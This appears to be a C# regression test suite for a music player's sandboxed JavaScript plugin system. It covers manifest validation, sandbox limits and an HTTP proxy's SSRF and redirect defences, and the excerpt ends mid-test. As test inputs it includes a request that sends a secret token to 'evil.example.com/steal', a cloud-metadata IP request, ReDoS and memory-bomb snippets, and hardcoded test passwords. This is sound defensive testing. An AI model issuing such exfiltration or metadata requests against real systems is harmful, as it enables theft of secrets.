using System.Net;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Http;
using Microsoft.Extensions.Logging.Abstractions;
using WinUIMusicPlayer.Model;
using WinUIMusicPlayer.Services.RemoteSources;
using WinUIMusicPlayer.Services.SourcePlugins;
using WinUIMusicPlayer.Services.WebDav;

namespace SourcePluginRegression;

internal static class Program
{
    private static async Task<int> Main(string[] args)
    {
        string? openListUrl = null;
        string? openListUser = "admin";
        string? openListPass = "SincerusTest!2026";
        string? openListMusicDir = null;
        string? repoRoot = null;

        for (int i = 0; i < args.Length; i++)
        {
            if (args[i] == "--openlist-url" && i + 1 < args.Length) openListUrl = args[++i];
            else if (args[i] == "--openlist-user" && i + 1 < args.Length) openListUser = args[++i];
            else if (args[i] == "--openlist-pass" && i + 1 < args.Length) openListPass = args[++i];
            else if (args[i] == "--openlist-music-dir" && i + 1 < args.Length) openListMusicDir = args[++i];
            else if (args[i] == "--repo-root" && i + 1 < args.Length) repoRoot = args[++i];
        }

        string tempRoot = Path.Combine(Path.GetTempPath(), "Sincerus-SourcePluginReg-" + Guid.NewGuid().ToString("N")[..8]);
        Directory.CreateDirectory(tempRoot);
        try
        {
            TestManifestValidationAndScanner(tempRoot);
            await TestJintSandboxAndLimitsAsync(tempRoot);
            await TestHostHttpProxySecurityAsync(tempRoot);
            await TestExpiringStreamOpenerAsync();
            await TestQuarantineAndPermissionDriftAsync(tempRoot);
            await TestMockCatalogPluginEndToEndAsync(tempRoot);

            if (!string.IsNullOrWhiteSpace(openListUrl))
            {
                await TestLiveOpenListPluginAsync(tempRoot, repoRoot ?? FindRepoRoot(), openListUrl, openListUser!, openListPass!, openListMusicDir);
            }

            Console.WriteLine("ALL SOURCE PLUGIN REGRESSION CHECKS PASSED.");
            return 0;
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"FAIL: {ex}");
            return 1;
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    private static void Assert(bool condition, string message)
    {
        if (!condition) throw new Exception("Assertion failed: " + message);
    }

    private static string FindRepoRoot()
    {
        string? dir = AppContext.BaseDirectory;
        while (!string.IsNullOrEmpty(dir))
        {
            if (File.Exists(Path.Combine(dir, "WinUIMusicPlayer.csproj"))) return dir;
            dir = Path.GetDirectoryName(dir);
        }
        return Directory.GetCurrentDirectory();
    }

    private static void TestManifestValidationAndScanner(string tempRoot)
    {
        string scanRoot = Path.Combine(tempRoot, "scan");
        Directory.CreateDirectory(scanRoot);

        // 1. Valid plugin in nested 1-level unzip directory
        string nestedDir = Path.Combine(scanRoot, "my-wrapper", "sample_tree");
        Directory.CreateDirectory(nestedDir);
        File.WriteAllText(Path.Combine(nestedDir, "manifest.json"), """
        {
          "schemaVersion": 1,
          "id": "sample.tree",
          "version": "1.0.0",
          "name": { "default": "Sample Tree" },
          "entry": "source.js",
          "catalogMode": "tree",
          "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true }
        }
        """);
        File.WriteAllText(Path.Combine(nestedDir, "helper.js"), "export const answer = 42;");
        File.WriteAllText(Path.Combine(nestedDir, "source.js"), "import { answer } from './helper.js'; export async function probe() { return { ok: answer === 42 }; }");

        // 2. Phase 2 ondemand plugin -> DeferredFeature
        string onDemandDir = Path.Combine(scanRoot, "radio-demo");
        Directory.CreateDirectory(onDemandDir);
        File.WriteAllText(Path.Combine(onDemandDir, "manifest.json"), """
        {
          "schemaVersion": 1,
          "id": "radio.demo",
          "version": "1.0.0",
          "name": { "default": "Radio Demo" },
          "entry": "source.js",
          "catalogMode": "ondemand",
          "permissions": { "usesUserBaseUri": false, "hosts": ["api.radio.example.com"] },
          "capabilities": { "onDemand": { "searchTracks": true, "liveStreams": true } }
        }
        """);
        File.WriteAllText(Path.Combine(onDemandDir, "source.js"), "export async function probe() { return { ok: true }; }");

        // 3. Invalid host wildcard (*.com) -> ManifestInvalid
        string badHostDir = Path.Combine(scanRoot, "bad-host");
        Directory.CreateDirectory(badHostDir);
        File.WriteAllText(Path.Combine(badHostDir, "manifest.json"), """
        {
          "schemaVersion": 1,
          "id": "bad.host",
          "version": "1.0.0",
          "name": { "default": "Bad Host" },
          "entry": "source.js",
          "catalogMode": "catalog",
          "permissions": { "usesUserBaseUri": false, "hosts": ["*.com"] }
        }
        """);
        File.WriteAllText(Path.Combine(badHostDir, "source.js"), "export async function probe() {}");

        // 4. Entry path traversal -> ManifestInvalid
        string traversalDir = Path.Combine(scanRoot, "bad-path");
        Directory.CreateDirectory(traversalDir);
        File.WriteAllText(Path.Combine(traversalDir, "manifest.json"), """
        {
          "schemaVersion": 1,
          "id": "bad.path",
          "version": "1.0.0",
          "name": { "default": "Bad Path" },
          "entry": "../escape.js",
          "catalogMode": "catalog",
          "permissions": { "usesUserBaseUri": true }
        }
        """);

        // 5. Duplicate ID arbitration: folder matching ID wins
        string dupA = Path.Combine(scanRoot, "sample.tree");
        Directory.CreateDirectory(dupA);
        File.WriteAllText(Path.Combine(dupA, "manifest.json"), """
        {
          "schemaVersion": 1,
          "id": "sample.tree",
          "version": "2.0.0",
          "name": { "default": "Sample Tree Winner" },
          "entry": "source.js",
          "catalogMode": "tree",
          "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true }
        }
        """);
        File.WriteAllText(Path.Combine(dupA, "source.js"), "export async function probe() { return { ok: true }; }");

        var scanner = new SourcePluginScanner(new Version(2, 0, 0, 0));
        var result = scanner.Scan(scanRoot);

        Assert(result.Payloads.ContainsKey("sample.tree"), "Expected sample.tree payload.");
        Assert(result.Payloads["sample.tree"].Descriptor.Version == "2.0.0", "Exact folder name match should win duplicate ID arbitration.");
        Assert(result.Descriptors.Any(d => d.Id == "sample.tree" && d.Status == MusicSourceProviderStatus.DuplicateId), "Loser duplicate should be marked DuplicateId.");
        Assert(result.Descriptors.Any(d => d.Id == "radio.demo" && d.Status == MusicSourceProviderStatus.DeferredFeature), "OnDemand plugin should be marked DeferredFeature.");
        Assert(result.Descriptors.Any(d => d.Id == "bad.host" && d.Status == MusicSourceProviderStatus.ManifestInvalid), "Wildcard *.com should fail validation.");
        Assert(result.Descriptors.Any(d => d.Id == "bad.path" && d.Status == MusicSourceProviderStatus.ManifestInvalid), "Path traversal entry should fail validation.");

        Console.WriteLine("PASS Manifest validation, 1-level nesting, OnDemand deferral, and duplicate ID arbitration");
    }

    private static async Task TestJintSandboxAndLimitsAsync(string tempRoot)
    {
        using var proxy = new HostHttpProxy();
        using var pool = new JintPluginRuntimePool(proxy, NullLogger.Instance);
        var scanner = new SourcePluginScanner(new Version(2, 0, 0, 0));

        CompiledSourcePluginPayload LoadInline(string id, Dictionary<string, string> files)
        {
            string dir = Path.Combine(tempRoot, "sandbox_" + id);
            Directory.CreateDirectory(dir);
            File.WriteAllText(Path.Combine(dir, "manifest.json"), $$"""
            {
              "schemaVersion": 1,
              "id": "{{id}}",
              "version": "1.0.0",
              "name": { "default": "{{id}}" },
              "entry": "source.js",
              "catalogMode": "catalog",
              "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true }
            }
            """);
            foreach (var pair in files)
            {
                string full = Path.Combine(dir, pair.Key);
                Directory.CreateDirectory(Path.GetDirectoryName(full)!);
                File.WriteAllText(full, pair.Value);
            }
            var scan = scanner.Scan(Path.GetDirectoryName(dir)!);
            return scan.Payloads[id];
        }

        var dummyCtx = new SourceConnectionContext(
            new WebDavSource { Id = 1, Kind = RemoteSourceKind.Plugin, ProviderId = "test", BaseUri = "http://127.0.0.1:9999/" },
            new Dictionary<string, string>(),
            new Dictionary<string, string> { ["secretKey"] = "SuperSecret!123" },
            "dev1",
            "en");

        // 1. AllowClr disabled + eval/Function blocked + relative ES module import + crypto works
        var p1 = LoadInline("sandbox.core", new Dictionary<string, string>
        {
            ["sub/util.js"] = "export function add(a, b) { return a + b; }",
            ["source.js"] = """
                import { add } from './sub/util.js';
                export async function probe(ctx) {
                  let evalBlocked = false;
                  try { eval('1+1'); } catch { evalBlocked = true; }
                  let fnBlocked = false;
                  try { new Function('return 1')(); } catch { fnBlocked = true; }
                  const clrBlocked = (typeof System === 'undefined') && (typeof importNamespace === 'undefined');
                  const hash = ctx.crypto.sha256('hello');
                  const secretHash = ctx.crypto.sha256Secret('prefix:{{secret:secretKey}}');
                  return {
                    sum: add(20, 22),
                    evalBlocked,
                    fnBlocked,
                    clrBlocked,
                    hasSecret: ctx.hasSecret('secretKey'),
                    noRawSecretInCtx: !JSON.stringify(ctx).includes('SuperSecret!123'),
                    hash,
                    secretHash
                  };
                }
            """
        });

        string? json = await pool.InvokeRawJsonAsync(p1, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None);
        Assert(json is not null, "Expected probe JSON.");
        using (var doc = JsonDocument.Parse(json!))
        {
            var r = doc.RootElement;
            Assert(r.GetProperty("sum").GetInt32() == 42, "Relative ES module import failed.");
            Assert(r.GetProperty("evalBlocked").GetBoolean(), "eval() must be blocked.");
            Assert(r.GetProperty("fnBlocked").GetBoolean(), "new Function() must be blocked.");
            Assert(r.GetProperty("clrBlocked").GetBoolean(), "CLR globals must be absent.");
            Assert(r.GetProperty("hasSecret").GetBoolean(), "ctx.hasSecret should return true.");
            Assert(r.GetProperty("noRawSecretInCtx").GetBoolean(), "Raw secret must not appear in ctx.");
            Assert(r.GetProperty("hash").GetString() == Convert.ToHexStringLower(SHA256.HashData("hello"u8)), "SHA256 mismatch.");
            Assert(r.GetProperty("secretHash").GetString() == Convert.ToHexStringLower(SHA256.HashData("prefix:SuperSecret!123"u8)), "Secret SHA256 mismatch.");
        }

        // 2. Infinite loop stopped by statement/timeout constraint
        var pLoop = LoadInline("sandbox.loop", new Dictionary<string, string>
        {
            ["source.js"] = "export async function probe() { let i = 0; while (true) { i++; } }"
        });
        await AssertThrowsCodeAsync(() => pool.InvokeRawJsonAsync(pLoop, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None, maxStatements: 50_000), "PluginTimeout", "Infinite loop");

        // 3. CancellationToken aborts running script
        using var cts = new CancellationTokenSource(TimeSpan.FromMilliseconds(40));
        bool cancelled = false;
        try
        {
            await pool.InvokeRawJsonAsync(pLoop, "probe", new PluginInvocationEnvelope(), dummyCtx, cts.Token, maxStatements: 100_000_000);
        }
        catch (OperationCanceledException) { cancelled = true; }
        Assert(cancelled, "CancellationToken must cancel running JS loop.");

        // 4. Allocation limit catches memory bomb
        var pMem = LoadInline("sandbox.mem", new Dictionary<string, string>
        {
            ["source.js"] = """
                export async function probe() {
                  const arr = [];
                  for (let i = 0; i < 50000; i++) {
                    arr.push('x'.repeat(2048) + i);
                  }
                  return { len: arr.length };
                }
            """
        });
        await AssertThrowsCodeAsync(() => pool.InvokeRawJsonAsync(pMem, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None, maxAllocatedBytes: 4L * 1024 * 1024), "PluginMemoryLimit", "Memory bomb");

        // 5. Recursion depth limit
        var pRec = LoadInline("sandbox.rec", new Dictionary<string, string>
        {
            ["source.js"] = "function f(n) { return f(n + 1); } export async function probe() { return f(0); }"
        });
        await AssertThrowsCodeAsync(() => pool.InvokeRawJsonAsync(pRec, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None), "PluginInvalid", "Recursion limit");

        // 6. ReDoS regex timeout
        var pRedos = LoadInline("sandbox.redos", new Dictionary<string, string>
        {
            ["source.js"] = "export async function probe() { return /^(a+)+$/.test('a'.repeat(30) + '!'); }"
        });
        await AssertThrowsCodeAsync(() => pool.InvokeRawJsonAsync(pRedos, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None), "PluginTimeout", "ReDoS timeout");

        // 7. Module loader blocks bare specifier & parent escape
        var pEscape = LoadInline("sandbox.escape", new Dictionary<string, string>
        {
            ["source.js"] = "import x from '../outside.js'; export async function probe() { return x; }"
        });
        await AssertThrowsCodeAsync(() => pool.InvokeRawJsonAsync(pEscape, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None), "PluginInvalid", "Module path escape");

        Console.WriteLine("PASS Jint 4 sandbox isolation (No-CLR, No-eval, ES modules, statement/CPU/cancel/memory/recursion/ReDoS/module-escape)");
    }

    private static async Task TestHostHttpProxySecurityAsync(string tempRoot)
    {
        // Spin up two distinct loopback origins to test cross-origin redirect header stripping & host allowlist.
        var builderA = WebApplication.CreateBuilder();
        builderA.WebHost.UseUrls("http://127.0.0.1:0");
        await using var appA = builderA.Build();

        var builderB = WebApplication.CreateBuilder();
        builderB.WebHost.UseUrls("http://127.0.0.1:0");
        await using var appB = builderB.Build();

        string? capturedBodyA = null;
        string? capturedAuthB = null;
        string? capturedCookieB = null;

        appB.MapGet("/media", (HttpContext ctx) =>
        {
            capturedAuthB = ctx.Request.Headers.Authorization.ToString();
            capturedCookieB = ctx.Request.Headers.Cookie.ToString();
            return Results.Bytes(Encoding.UTF8.GetBytes("AUDIO-BYTES"), "application/octet-stream");
        });
        await appB.StartAsync();
        string urlB = appB.Urls.First();

        appA.MapPost("/echo", async (HttpContext ctx) =>
        {
            using var reader = new StreamReader(ctx.Request.Body);
            capturedBodyA = await reader.ReadToEndAsync();
            return Results.Content("{\"ok\":true}", "application/json");
        });
        appA.MapGet("/redir", () => Results.Redirect(urlB + "/media"));
        await appA.StartAsync();
        string urlA = appA.Urls.First();

        using var proxy = new HostHttpProxy();
        var ctxA = new SourceConnectionContext(
            new WebDavSource { Id = 10, Kind = RemoteSourceKind.Plugin, ProviderId = "sec.test", BaseUri = urlA + "/" },
            new Dictionary<string, string>(),
            new Dictionary<string, string>
            {
                ["password"] = "p@ss\"with\\quote",
                ["token"] = "SECRET-TOKEN-999"
            },
            "dev1",
            "en");

        var permsPrivate = new MusicSourcePermissions(true, AllowPrivateNetwork: true, Hosts: [], AllowCrossOriginMediaRedirects: true, AllowedMediaHeaders: ["Referer"]);
        var permsPublicOnly = new MusicSourcePermissions(true, AllowPrivateNetwork: false, Hosts: [], AllowCrossOriginMediaRedirects: false, AllowedMediaHeaders: []);

        // 1. JSON-escaped secret expansion works cleanly with quotes & backslashes on authorized host
        var echoRes = await proxy.SendPluginApiRequestAsync(new PluginHttpRequestDto
        {
            Method = "POST",
            Url = urlA + "/echo",
            Headers = new Dictionary<string, string> { ["Authorization"] = "Bearer {{secret:token}}" },
            Body = "{\"password\":\"{{secretJson:password}}\"}"
        }, permsPrivate, ctxA, false, CancellationToken.None);
        Assert(echoRes.Ok, "Expected echo request to succeed.");
        using (var parsed = JsonDocument.Parse(capturedBodyA!))
        {
            Assert(parsed.RootElement.GetProperty("password").GetString() == "p@ss\"with\\quote", "JSON secret escaping failed.");
        }

        // 2. Unauthorized external host blocked
        await AssertThrowsCodeAsync(() => proxy.SendPluginApiRequestAsync(new PluginHttpRequestDto
        {
            Method = "GET",
            Url = "https://evil.example.com/steal?t={{secretUri:token}}"
        }, permsPrivate, ctxA, false, CancellationToken.None), "PluginHostBlocked", "Unauthorized host");

        // 3. Private loopback blocked when allowPrivateNetwork == false
        await AssertThrowsCodeAsync(() => proxy.SendPluginApiRequestAsync(new PluginHttpRequestDto
        {
            Method = "GET",
            Url = urlA + "/echo"
        }, permsPublicOnly, ctxA, false, CancellationToken.None), "PluginHostBlocked", "Private network SSRF");

        // 4. Cloud metadata IP blocked EVEN when allowPrivateNetwork == true
        var permsWithMeta = new MusicSourcePermissions(false, AllowPrivateNetwork: true, Hosts: ["169.254.169.254"], AllowCrossOriginMediaRedirects: false, AllowedMediaHeaders: []);
        await AssertThrowsCodeAsync(() => proxy.SendPluginApiRequestAsync(new PluginHttpRequestDto
        {
            Method = "GET",
            Url = "http://169.254.169.254/latest/meta-data/"
        }, permsWithMeta, ctxA, false, CancellationToken.None), "PluginHostBlocked", "Cloud metadata IP");

        // 5. Cross-origin media redirect strips Authorization & Cookie headers!
        var media = new ResolvedMediaStream(
            new Uri(urlA + "/redir"),
            "GET",
            new Dictionary<string, string>
            {
                ["Authorization"] = "Bearer {{secret:token}}",
                ["Cookie"] = "sid=123",
                ["Referer"] = "https://safe.example/"
            },
            CanSeek: true,
            Length: 11,
            ETag: "",
            Modified: null,
            Extension: "flac",
            ExpiresAtUtc: null,
            FollowRedirects: true);
        await using (var resp = await proxy.OpenMediaAsync(media, permsPrivate, ctxA, false, null, null, true, CancellationToken.None))
        {
            Assert(resp.IsRedirected, "Expected redirected flag.");
            Assert(string.IsNullOrEmpty(capturedAuthB), $"Authorization must be stripped on cross-origin redirect, got '{capturedAuthB}'.");
            Assert(string.IsNullOrEmpty(capturedCookieB), $"Cookie must be stripped on cross-origin redirect, got '{capturedCookieB}'.");
        }

        Console.WriteLine("PASS HostHttpProxy security (JSON secret escaping, host allowlist, private SSRF, cloud metadata, cross-origin redirect stripping)");
    }

    private static async Task TestExpiringStreamOpenerAsync()
    {
        int resolveCount = 0;
        var fakeClock = new MutableTimeProvider(DateTimeOffset.UtcNow);
        var opener = new ExpiringStreamOpener(
            resolveStream: (reason, _) =>
            {
                int n = Interlocked.Increment(ref resolveCount);
                return Task.FromResult(new ResolvedMediaStream(
                    new Uri($"http://127.0.0.1/stream/{n}"),
                    "GET",
                    new Dictionary<string, string>(),
                    true, 100, "", null, "flac",
                    ExpiresAtUtc: fakeClock.GetUtcNow().AddSeconds(60),
                    FollowRedirects: false));
            },
            openResolved: (media, start, end, fg, _) =>
            {
                if (media.Url.AbsolutePath.EndsWith("/2", StringComparison.Ordinal))
                    throw new WebDavException("RequestFailed", HttpStatusCode.Forbidden);
                var msg = new HttpResponseMessage(HttpStatusCode.OK);
                return Task.FromResult(new WebDavResponse(msg, new MemoryStream([1, 2, 3]), new SemaphoreSlim(0, 1), null));
            },
            clock: fakeClock);

        // First open resolves (#1)
        await using (await opener.OpenAsync(0, 2, true, CancellationToken.None)) { }
        Assert(resolveCount == 1, "Expected 1st resolve.");

        // Second open within lifetime reuses cache (#1)
        await using (await opener.OpenAsync(0, 2, true, CancellationToken.None)) { }
        Assert(resolveCount == 1, "Expected cached stream reuse.");

        // Advance past 30s lead time -> triggers pre-expiry refresh (#2), which returns 403 -> triggers 1 transparent retry (#3)!
        fakeClock.Advance(TimeSpan.FromSeconds(40));
        await using (await opener.OpenAsync(0, 2, true, CancellationToken.None)) { }
        Assert(resolveCount == 3, $"Expected pre-expiry (#2) + 403 retry (#3), got {resolveCount}.");

        Console.WriteLine("PASS ExpiringStreamOpener pre-expiry refresh & 403 transparent retry");
    }

    private static async Task TestQuarantineAndPermissionDriftAsync(string tempRoot)
    {
        string stateDir = Path.Combine(tempRoot, "state");
        var store = new SourcePluginQuarantineStore(stateDir);

        // Crash probe recovery
        store.BeginProbe("crash.plugin", "hash-v1");
        var crashed = store.CheckPreviousCrashOnStartup();
        Assert(crashed is { PluginId: "crash.plugin", ContentHash: "hash-v1" }, "Startup crash detection failed.");
        Assert(store.IsQuarantined("crash.plugin", "hash-v1", out _), "Crashed plugin hash should be quarantined.");
        Assert(!store.IsQuarantined("crash.plugin", "hash-v2", out _), "Updated contentHash should auto-unquarantine.");

        // Permission drift triggers PendingPermissionReview
        var registry = new MusicSourceProviderRegistry();
        var descV1 = new MusicSourceProviderDescriptor(
            "perm.plugin", false, MusicSourceProviderStatus.Ready, "1.0.0", "test", "\uE753", SourceCatalogMode.Catalog,
            new Dictionary<string, string> { ["default"] = "Perm Plugin" },
            new Dictionary<string, string>(),
            new MusicSourcePermissions(true, false, ["api.a.example"], false, []),
            new MusicSourceProviderCapabilities(), []);
        var descV2 = descV1 with
        {
            Permissions = new MusicSourcePermissions(true, false, ["api.a.example", "api.b.example"], false, [])
        };

        var savedSource = new WebDavSource
        {
            Id = 5,
            Kind = RemoteSourceKind.Plugin,
            ProviderId = "perm.plugin",
            ApprovedPermissionsHash = descV1.PermissionsHash
        };
        registry.ReplacePlugins([descV1], new Dictionary<string, IMusicSourceProvider>(), new HashSet<string> { "perm.plugin" });
        Assert(registry.GetSourceHealth(savedSource) == SourcePluginHealthState.Ready, "Matching permissions hash should be Ready.");

        registry.ReplacePlugins([descV2], new Dictionary<string, IMusicSourceProvider>(), new HashSet<string> { "perm.plugin" });
        Assert(registry.GetSourceHealth(savedSource) == SourcePluginHealthState.PendingPermissionReview, "Changed permissions hash must trigger PendingPermissionReview.");

        // Plugin removed -> PluginMissing
        registry.ReplacePlugins([], new Dictionary<string, IMusicSourceProvider>(), new HashSet<string> { "perm.plugin" });
        Assert(registry.GetSourceHealth(savedSource) == SourcePluginHealthState.PluginMissing, "Removed plugin must report PluginMissing.");

        await Task.CompletedTask;
        Console.WriteLine("PASS Quarantine crash recovery, contentHash unquarantine, and permission drift detection");
    }

    private static async Task TestMockCatalogPluginEndToEndAsync(string tempRoot)
    {
        var builder = WebApplication.CreateBuilder();
        builder.WebHost.UseUrls("http://127.0.0.1:0");
        await using var app = builder.Build();

        byte[] audioBytes = new byte[4096];
        for (int i = 0; i < audioBytes.Length; i++) audioBytes[i] = (byte)(i % 251);
        const string strongEtag = "\"mock-etag-v1\"";

        app.MapPost("/login", () => Results.Content("{\"token\":\"tok-1\",\"user\":\"u1\"}", "application/json"));
        app.MapGet("/ping", (HttpContext ctx) => ctx.Request.Headers.Authorization == "Bearer tok-1" ? Results.Content("{\"ok\":true}", "application/json") : Results.Unauthorized());
        app.MapGet("/tracks", (int page) => page == 1
            ? Results.Content($$"""{"items":[{"id":"t1","title":"Catalog Song 1","artist":"Artist A","album":"Album A","length":{{audioBytes.Length}},"etag":"\"mock-etag-v1\""}],"next":"2"}""", "application/json")
            : Results.Content($$"""{"items":[{"id":"t2","title":"Catalog Song 2","artist":"Artist B","album":"Album B","length":{{audioBytes.Length}},"etag":"\"mock-etag-v1\""}],"next":null}""", "application/json"));
        app.MapGet("/lyrics/{id}", (string id) => Results.Text("[00:00.00]Lyrics for " + id));
        app.MapGet("/audio/{id}", (HttpContext ctx) =>
        {
            ctx.Response.Headers.ETag = strongEtag;
            ctx.Response.Headers.AcceptRanges = "bytes";
            string range = ctx.Request.Headers.Range.ToString();
            if (range.StartsWith("bytes=", StringComparison.Ordinal))
            {
                string[] parts = range[6..].Split('-');
                int start = int.Parse(parts[0]);
                int end = parts.Length > 1 && parts[1].Length > 0 ? Math.Min(int.Parse(parts[1]), audioBytes.Length - 1) : audioBytes.Length - 1;
                ctx.Response.StatusCode = 206;
                ctx.Response.Headers.ContentRange = $"bytes {start}-{end}/{audioBytes.Length}";
                return Results.Bytes(audioBytes[start..(end + 1)], "audio/flac");
            }
            return Results.Bytes(audioBytes, "audio/flac");
        });
        await app.StartAsync();
        string baseUrl = app.Urls.First();

        string pluginDir = Path.Combine(tempRoot, "mockcat", "mock.catalog");
        Directory.CreateDirectory(pluginDir);
        File.WriteAllText(Path.Combine(pluginDir, "manifest.json"), """
        {
          "schemaVersion": 1,
          "id": "mock.catalog",
          "version": "1.0.0",
          "name": { "default": "Mock Catalog" },
          "entry": "source.js",
          "catalogMode": "catalog",
          "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true },
          "capabilities": { "covers": false, "lyrics": true }
        }
        """);
        File.WriteAllText(Path.Combine(pluginDir, "source.js"), """
            export async function authenticate(ctx) {
              const res = await ctx.http.request({ method: 'POST', url: ctx.baseUri + 'login' });
              const d = JSON.parse(res.text);
              return { accountId: d.user, token: d.token };
            }
            export async function probe(ctx, input) {
              const res = await ctx.http.request({ method: 'GET', url: ctx.baseUri + 'ping', headers: { Authorization: 'Bearer ' + input.session.token } });
              if (!res.ok) ctx.fail('AuthenticationFailed');
              return { ok: true };
            }
            export async function enumerateCatalog(ctx, input) {
              const page = input.cursor ? Number(input.cursor) : 1;
              const res = await ctx.http.request({ method: 'GET', url: ctx.baseUri + 'tracks?page=' + page });
              const d = JSON.parse(res.text);
              return {
                tracks: d.items.map(t => ({ id: t.id, title: t.title, artist: t.artist, album: t.album, extension: 'flac', length: t.length, etag: t.etag })),
                nextCursor: d.next
              };
            }
            export async function resolveStream(ctx, input) {
              return { url: ctx.baseUri + 'audio/' + input.trackId, canSeek: true, etag: '"mock-etag-v1"', followRedirects: false };
            }
            export async function readLyrics(ctx, input) {
              const res = await ctx.http.request({ method: 'GET', url: ctx.baseUri + 'lyrics/' + input.trackId });
              return { candidates: [res.text] };
            }
        """);

        var scanner = new SourcePluginScanner(new Version(2, 0, 0, 0));
        var payload = scanner.Scan(Path.Combine(tempRoot, "mockcat")).Payloads["mock.catalog"];
        using var proxy = new HostHttpProxy();
        using var pool = new JintPluginRuntimePool(proxy, NullLogger.Instance);
        var provider = new JintMusicSourceProvider(payload, pool, proxy);

        var source = new WebDavSource { Id = 42, Kind = RemoteSourceKind.Plugin, ProviderId = "mock.catalog", BaseUri = baseUrl + "/" };
        var connCtx = new SourceConnectionContext(source, new Dictionary<string, string>(), new Dictionary<string, string>(), "dev", "en");

        var session = await provider.AuthenticateAsync(connCtx, CancellationToken.None);
        await provider.ProbeAsync(session, CancellationToken.None);

        var tracks = new List<CatalogTrack>();
        await foreach (var t in provider.EnumerateAsync(session, CancellationToken.None)) tracks.Add(t);
        Assert(tracks.Count == 2 && tracks[0].Title == "Catalog Song 1" && tracks[1].Title == "Catalog Song 2", "Expected 2 paginated catalog tracks.");

        var lyrics = await provider.ReadLyricsAsync(session, "t1", CancellationToken.None);
        Assert(lyrics.Count == 1 && lyrics[0].Contains("Lyrics for t1"), "Expected plugin lyrics.");

        // Verify RemoteAudioCache + RemoteReadSession Range playback + offline replay after server stops!
        var audioCache = new RemoteAudioCache();
        string cacheDir = Path.Combine(tempRoot, "audio-cache");
        audioCache.Configure(true, cacheDir, 1024L * 1024 * 1024);
        var entry = new WebDavEntry("t1", "t1.flac", false, audioBytes.Length, strongEtag, null);
        var opener = provider.CreateAudioOpener(_ => Task.FromResult(session), () => { }, "t1");
        await using (var readSession = await RemoteReadSession.CreateAsync(opener, entry, audioCache, "remote://42/t1", probeRange: true, CancellationToken.None))
        {
            readSession.SetPlaying(true);
            byte[] buf = new byte[audioBytes.Length];
            int total = 0;
            while (total < buf.Length)
            {
                int n = await readSession.ReadAsync(buf.AsMemory(total), total, CancellationToken.None);
                if (n == 0) break;
                total += n;
            }
            Assert(total == audioBytes.Length && buf.AsSpan().SequenceEqual(audioBytes), "Streamed bytes mismatch.");
        }
        Assert(audioCache.HasCompleteFile("remote://42/t1", entry), "Expected complete audio cache file after session commit.");

        // Now STOP the mock server and verify cache-only offline playback succeeds even with an opener that throws PluginMissing!
        await app.StopAsync();
        Func<long?, long?, bool, CancellationToken, Task<WebDavResponse>> missingPluginOpener = (_, _, _, _) => throw new WebDavException("PluginMissing");
        await using (var offlineSession = await RemoteReadSession.CreateAsync(missingPluginOpener, entry, audioCache, "remote://42/t1", probeRange: true, CancellationToken.None, cacheOnly: true))
        {
            Assert(offlineSession.HasCompleteCache, "Offline session should use complete cache.");
            byte[] buf = new byte[512];
            int n = await offlineSession.ReadAsync(buf.AsMemory(), 1024, CancellationToken.None);
            Assert(n == 512 && buf.AsSpan().SequenceEqual(audioBytes.AsSpan(1024, 512)), "Offline cached seek read mismatch.");
        }

        Console.WriteLine("PASS Catalog plugin E2E (auth, probe, paginated enumerate, lyrics, Range playback, disk cache, offline playback after plugin removal)");
    }

    private static async Task TestLiveOpenListPluginAsync(string tempRoot, string repoRoot, string openListUrl, string user, string pass, string? musicDir)
    {
        string sampleDir = Path.Combine(repoRoot, "docs", "SourcePluginSamples");
        Assert(Directory.Exists(Path.Combine(sampleDir, "openlist")), $"OpenList sample plugin not found under {sampleDir}");

        var scanner = new SourcePluginScanner(new Version(2, 0, 0, 0));
        var scan = scanner.Scan(sampleDir);
        Assert(scan.Payloads.TryGetValue("openlist", out var payload), "Failed to scan/prepare official openlist sample plugin.");

        using var proxy = new HostHttpProxy();
        using var pool = new JintPluginRuntimePool(proxy, NullLogger.Instance);
        var provider = new JintMusicSourceProvider(payload!, pool, proxy);

        string normalizedUrl = WebDavTransport.NormalizeRoot(openListUrl).AbsoluteUri;
        var source = new WebDavSource { Id = 99, Kind = RemoteSourceKind.Plugin, ProviderId = "openlist", BaseUri = normalizedUrl };

        // Negative auth check: wrong password must fail with AuthenticationFailed
        var badCtx = new SourceConnectionContext(
            source,
            new Dictionary<string, string> { ["baseUri"] = normalizedUrl, ["authMode"] = "password", ["username"] = user },
            new Dictionary<string, string> { ["password"] = "WrongPassword!000" },
            "dev-openlist",
            "zh-CN");
        await AssertThrowsCodeAsync(() => provider.AuthenticateAsync(badCtx, CancellationToken.None), "AuthenticationFailed", "OpenList wrong password");

        // Positive login + probe
        var goodCtx = new SourceConnectionContext(
            source,
            new Dictionary<string, string> { ["baseUri"] = normalizedUrl, ["authMode"] = "password", ["username"] = user },
            new Dictionary<string, string> { ["password"] = pass },
            "dev-openlist",
            "zh-CN");
        var session = await provider.AuthenticateAsync(goodCtx, CancellationToken.None);
        Assert(!string.IsNullOrWhiteSpace(session.Authorization), "Expected JWT token from OpenList login.");
        await provider.ProbeAsync(session, CancellationToken.None);

        // Recursive tree walk under /music
        var discoveredFiles = new Dictionary<string, RemoteTreeEntry>(StringComparer.Ordinal);
        var queue = new Queue<string>();
        queue.Enqueue("/music");
        while (queue.TryDequeue(out string? dir))
        {
            await foreach (var entry in provider.ListDirectoryAsync(session, dir, CancellationToken.None))
            {
                if (entry.IsDirectory) queue.Enqueue(entry.Path);
                else discoveredFiles[entry.Path] = entry;
            }
        }

        Assert(discoveredFiles.Keys.Any(k => k.EndsWith(".flac", StringComparison.OrdinalIgnoreCase)), "Expected FLAC track in OpenList /music.");
